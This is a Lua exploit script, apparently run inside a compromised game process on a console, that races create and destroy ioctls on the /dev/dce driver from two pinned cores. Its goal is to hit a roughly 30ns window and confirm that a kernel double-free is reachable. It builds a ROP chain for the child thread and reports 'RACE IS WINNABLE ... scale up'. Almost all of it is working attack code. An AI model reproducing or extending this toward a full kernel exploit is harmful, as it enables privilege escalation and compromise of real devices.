-- F6 create/destroy race in the GAME process, HIGH-ITERATION. The create post-unlock window
-- (0x808a1008 unlock -> 0x808a1026) is ~30ns, no sleep -> needs many tightly-overlapped attempts.
-- Child (pinned core5): long unrolled destroy-spam on id 0x10. Main (pinned core0): tight create/query loop
-- on id 0x10. Detect window hit = create ok then query says gone (child freed inside main's create window).
-- Re-spawn the child OUTER times to multiply attempts. Non-destructive (single id, no reclaim/forge).
-- Run: python3 send_lua.py 192.168.48.93 9026 dce_f6_race.lua

syscall.resolve({ getpid = 20, open = 5, close = 6, ioctl = 54, cpuset_setaffinity = 0x1e8 })

local DCE_IOCTL = 0xc0588212
local ARGLEN = 0x58
local MAIN_CORE, CHILD_CORE = 0, 5
local CHILD_DESTROYS = 500
local MAIN_ROUNDS = 600
local OUTER = 6
local F = 0x1000  -- id 0x10

local function num(x) if type(x)=="number" then return x end return x:tonumber() end
local function cstr(s) local p=memory.alloc(#s+1); for i=1,#s do memory.write_byte(p+i-1,s:byte(i)) end; memory.write_byte(p+#s,0); return p end
local function wr32(p,v) memory.write_byte(p,v%256); memory.write_byte(p+1,math.floor(v/256)%256); memory.write_byte(p+2,math.floor(v/65536)%256); memory.write_byte(p+3,math.floor(v/16777216)%256) end
local function mkarg(op) local a=memory.alloc(ARGLEN); for i=0,ARGLEN-1 do memory.write_byte(a+i,0) end; wr32(a,op); wr32(a+4,F); return a end
local function mkmask(core) local m=memory.alloc(0x10); memory.write_qword(m,0); memory.write_qword(m+8,0); memory.write_byte(m+math.floor(core/8), 2^(core%8)); return m end

function main()
  print("[F6R] pid=" .. num(syscall.getpid()) .. " fw=" .. tostring(FW_VERSION))
  syscall.cpuset_setaffinity(3,1,-1,0x10, mkmask(MAIN_CORE))
  local fd = num(syscall.open(cstr("/dev/dce"), 2, 0))
  print("[F6R] dce fd=" .. fd .. " child_destroys=" .. CHILD_DESTROYS .. " main_rounds=" .. MAIN_ROUNDS .. " outer=" .. OUTER)
  if fd < 0 then print("[F6R] open failed"); return end

  local destroy_arg = mkarg(1)
  local create_arg, query_arg = mkarg(0), mkarg(2)
  local child_mask = mkmask(CHILD_CORE)
  local total_hits, total_creates = 0, 0

  for outer = 1, OUTER do
    -- fresh child each outer pass: pin core5, long destroy-spam, exit
    local chain = ropchain({ stack_size = 0x30000, fcall_stub_padding_size = 0x50000 })
    chain:push_syscall(syscall.cpuset_setaffinity, 3, 1, -1, 0x10, child_mask)
    for _ = 1, CHILD_DESTROYS do chain:push_syscall(syscall.ioctl, fd, DCE_IOCTL, destroy_arg) end
    local child = thread:new(chain)
    child:run(true)
    -- main: tight create/query, let the child do the frees
    for _ = 1, MAIN_ROUNDS do
      local rc = num(syscall.ioctl(fd, DCE_IOCTL, create_arg))
      if rc == 0 then
        total_creates = total_creates + 1
        local rq = num(syscall.ioctl(fd, DCE_IOCTL, query_arg))
        if rq ~= 0 then total_hits = total_hits + 1 end   -- freed inside the create->query gap
      end
    end
    child:join()
  end

  print(string.format("[F6R] creates_ok=%d WINDOW_HITS=%d  (attempts ~= %d)", total_creates, total_hits, total_creates))
  print("[F6R] " .. (total_hits > 0 and ("RACE IS WINNABLE: "..total_hits.." hits -> double-free reachable, scale up") or "0 hits - window too tight for this iteration count"))
  syscall.close(fd)
  print("[F6R] done")
end
main()
